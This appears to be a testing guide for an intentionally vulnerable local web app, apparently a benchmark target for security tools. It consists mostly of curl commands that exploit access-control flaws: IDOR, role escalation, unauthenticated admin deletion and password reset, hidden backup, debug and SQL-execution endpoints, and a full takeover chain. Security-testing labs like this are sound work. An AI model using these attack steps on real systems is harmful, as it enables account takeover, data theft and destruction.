# Vulnerability Testing Guide

This guide provides step-by-step instructions to manually test each vulnerability.

## Prerequisites

1. Start the application: `npm start`
2. Application running on: `http://localhost:3000`
3. Have curl installed or use a tool like Postman/Insomnia

## Test 1: CWE-639 - IDOR (Insecure Direct Object Reference)

### View Other Users' Profiles

```bash
# No authentication needed - view alice's profile
curl http://localhost:3000/api/profile/1

# View bob's profile
curl http://localhost:3000/api/profile/2

# View carol's profile
curl http://localhost:3000/api/profile/3

# View dave's (admin) profile
curl http://localhost:3000/api/profile/4
```

**Expected Result:** You can view any user's profile without authentication.

### Modify Other Users' Profiles

```bash
# Update bob's profile without being bob
curl -X PUT http://localhost:3000/api/profile/2 \
  -H "Content-Type: application/json" \
  -d '{
    "full_name": "Hacked Bob",
    "bio": "This was changed by an attacker",
    "phone": "000-0000",
    "address": "Hacker Address"
  }'
```

**Expected Result:** Profile updated without ownership verification.

---

## Test 2: CWE-269 - Privilege Escalation

### Step 1: Login as Regular User

```bash
# Login as alice (regular user)
curl -X POST http://localhost:3000/api/login \
  -H "Content-Type: application/json" \
  -c cookies.txt \
  -d '{
    "username": "alice",
    "password": "password123"
  }'
```

### Step 2: Check Current Role

```bash
curl http://localhost:3000/api/me \
  -b cookies.txt
```

**Expected Output:** `"role": "user"`

### Step 3: Escalate to Admin

```bash
curl -X POST http://localhost:3000/api/user/updateRole \
  -H "Content-Type: application/json" \
  -b cookies.txt \
  -d '{"role": "admin"}'
```

### Step 4: Verify Escalation

```bash
curl http://localhost:3000/api/me \
  -b cookies.txt
```

**Expected Output:** `"role": "admin"`

**Result:** Regular user successfully escalated to admin!

---

## Test 3: CWE-862 - Missing Authorization

### Access Admin Endpoints Without Auth

```bash
# Get all users - no authentication needed!
curl http://localhost:3000/api/admin/users

# Response shows all user data including emails and roles
```

### Delete User Without Auth

```bash
# First, check users exist
curl http://localhost:3000/api/admin/users

# Delete user with ID 2 (bob) - no auth required!
curl -X DELETE http://localhost:3000/api/admin/user/2

# Verify deletion
curl http://localhost:3000/api/admin/users
```

**Expected Result:** User deleted without any authorization check.

---

## Test 4: CWE-863 - Incorrect Authorization

### Test 4a: View All Tickets as Regular User

```bash
# Login as alice (regular user)
curl -X POST http://localhost:3000/api/login \
  -H "Content-Type: application/json" \
  -c cookies.txt \
  -d '{
    "username": "alice",
    "password": "password123"
  }'

# Access all tickets (should be admin-only, but only checks if logged in)
curl http://localhost:3000/api/tickets/all \
  -b cookies.txt
```

**Expected Result:** Alice (regular user) sees ALL tickets in the system.

### Test 4b: Edit Other Users' Tickets

```bash
# First, get all tickets to find a ticket owned by bob (user_id: 2)
curl http://localhost:3000/api/tickets/all -b cookies.txt

# Edit bob's ticket by providing his userId in the request
# (The server trusts the client-provided userId!)
curl -X PUT http://localhost:3000/api/tickets/1/edit \
  -H "Content-Type: application/json" \
  -b cookies.txt \
  -d '{
    "userId": 2,
    "title": "Modified by attacker",
    "description": "This was changed without authorization",
    "status": "closed"
  }'
```

**Expected Result:** Ticket modified because server trusts client-provided userId.

---

## Test 5: CWE-284 - Improper Access Control

### Test 5a: Access Stats with Weak Authorization

```bash
# First escalate to admin (using CWE-269)
curl -X POST http://localhost:3000/api/login \
  -H "Content-Type: application/json" \
  -c cookies.txt \
  -d '{"username": "alice", "password": "password123"}'

curl -X POST http://localhost:3000/api/user/updateRole \
  -H "Content-Type: application/json" \
  -b cookies.txt \
  -d '{"role": "admin"}'

# Now access stats (uses weak session.role check)
curl http://localhost:3000/api/admin/stats \
  -b cookies.txt
```

**Expected Result:** Stats accessible after privilege escalation.

### Test 5b: Reset Any User's Password

```bash
# No authorization check at all!
curl -X POST http://localhost:3000/api/admin/reset-password/1 \
  -H "Content-Type: application/json" \
  -d '{
    "newPassword": "hacked123"
  }'
```

**Expected Result:** Password reset without any authorization.

**Verify:**
```bash
# Try logging in with new password
curl -X POST http://localhost:3000/api/login \
  -H "Content-Type: application/json" \
  -d '{
    "username": "alice",
    "password": "hacked123"
  }'
```

---

## Test 6: CWE-285 - Improper Authorization

### Test 6a: Create Ticket for Another User

```bash
# Login as alice
curl -X POST http://localhost:3000/api/login \
  -H "Content-Type: application/json" \
  -c cookies.txt \
  -d '{"username": "alice", "password": "password123"}'

# Create ticket for bob (userId: 2) - server trusts client input!
curl -X POST http://localhost:3000/api/tickets/create \
  -H "Content-Type: application/json" \
  -b cookies.txt \
  -d '{
    "userId": 2,
    "title": "Fake ticket created by alice",
    "description": "This ticket appears to be from bob but was created by alice",
    "priority": "high"
  }'
```

**Expected Result:** Ticket created under bob's name by alice.

### Test 6b: View Any User's Tickets

```bash
# View alice's tickets (userId: 1)
curl http://localhost:3000/api/tickets/user/1

# View bob's tickets (userId: 2)
curl http://localhost:3000/api/tickets/user/2

# View carol's tickets (userId: 3)
curl http://localhost:3000/api/tickets/user/3

# View dave's tickets (userId: 4)
curl http://localhost:3000/api/tickets/user/4
```

**Expected Result:** All users' tickets accessible without authorization.

---

## Test 7: CWE-425 - Forced Browsing

### Test 7a: Access Hidden Backup Endpoint

```bash
# No authentication needed - direct URL access
curl http://localhost:3000/api/internal/backup
```

**Expected Result:** Complete database dump including:
- All users (with hashed passwords)
- All profiles
- All tickets

### Test 7b: Access Debug Endpoint

```bash
curl http://localhost:3000/api/internal/debug
```

**Expected Result:** Sensitive debug information including:
- Environment variables
- Session data
- HTTP headers

### Test 7c: Execute Arbitrary SQL

```bash
# Execute any SQL query!
curl -X POST http://localhost:3000/api/internal/execute \
  -H "Content-Type: application/json" \
  -d '{
    "query": "SELECT * FROM users"
  }'

# Drop tables (DON'T DO THIS - just demonstrating the risk)
# curl -X POST http://localhost:3000/api/internal/execute \
#   -H "Content-Type: application/json" \
#   -d '{"query": "DROP TABLE users"}'
```

**Expected Result:** Arbitrary SQL execution with full database access.

---

## Complete Exploitation Chain

Here's a complete attack chain combining multiple vulnerabilities:

```bash
# 1. Start as anonymous user
echo "=== Step 1: Discover hidden backup endpoint ==="
curl http://localhost:3000/api/internal/backup > backup.json

# 2. Extract user information
echo -e "\n=== Step 2: View all user profiles via IDOR ==="
curl http://localhost:3000/api/profile/1
curl http://localhost:3000/api/profile/2
curl http://localhost:3000/api/profile/3
curl http://localhost:3000/api/profile/4

# 3. Register new account
echo -e "\n=== Step 3: Register as attacker ==="
curl -X POST http://localhost:3000/api/register \
  -H "Content-Type: application/json" \
  -d '{
    "username": "attacker",
    "email": "attacker@evil.com",
    "password": "password123"
  }'

# 4. Login as attacker
echo -e "\n=== Step 4: Login ==="
curl -X POST http://localhost:3000/api/login \
  -H "Content-Type: application/json" \
  -c cookies.txt \
  -d '{
    "username": "attacker",
    "password": "password123"
  }'

# 5. Escalate to admin
echo -e "\n=== Step 5: Escalate to admin ==="
curl -X POST http://localhost:3000/api/user/updateRole \
  -H "Content-Type: application/json" \
  -b cookies.txt \
  -d '{"role": "admin"}'

# 6. Access admin functions
echo -e "\n=== Step 6: Access admin data ==="
curl http://localhost:3000/api/admin/users -b cookies.txt
curl http://localhost:3000/api/admin/stats -b cookies.txt

# 7. Modify other users' data
echo -e "\n=== Step 7: Modify admin profile ==="
curl -X PUT http://localhost:3000/api/profile/4 \
  -H "Content-Type: application/json" \
  -d '{
    "full_name": "Compromised Admin",
    "bio": "Account taken over",
    "phone": "000-0000",
    "address": "Attacker controlled"
  }'

# 8. Create malicious tickets for other users
echo -e "\n=== Step 8: Create tickets for victims ==="
curl -X POST http://localhost:3000/api/tickets/create \
  -H "Content-Type: application/json" \
  -b cookies.txt \
  -d '{
    "userId": 4,
    "title": "SECURITY BREACH",
    "description": "Your account has been compromised",
    "priority": "critical"
  }'

echo -e "\n=== Complete system takeover achieved ==="
```

---

## Testing with Browser DevTools

1. Open browser to `http://localhost:3000`
2. Login as alice
3. Open DevTools (F12) → Network tab
4. Go to Dashboard and click buttons
5. Observe requests in Network tab
6. Right-click any request → Copy as cURL
7. Modify parameters and re-run

## Automated Testing

Use tools like:
- **Burp Suite** - Intercept and modify requests
- **OWASP ZAP** - Automated vulnerability scanning
- **Postman** - API testing with collections
- **curl scripts** - Automated test suites

## Cleanup

To reset the database after testing:

```bash
npm run init-db
```

This will restore all test accounts and remove any changes.

---

## Security Agent Detection Points

Your security testing tool should detect:

1. **IDOR:** Profile endpoints accept ID parameters without authorization
2. **Privilege Escalation:** Role can be modified via API call
3. **Missing Auth:** Admin endpoints accessible without authentication
4. **Incorrect Auth:** Endpoints check login but not role
5. **Improper Access:** Inconsistent authorization implementation
6. **Client Trust:** Server trusts client-submitted authorization data
7. **Hidden Endpoints:** /api/internal/* endpoints not documented but accessible

## Notes

- All vulnerabilities are intentional
- Test in isolated environment only
- Do not use these patterns in production code
- Reset database between test runs for consistency
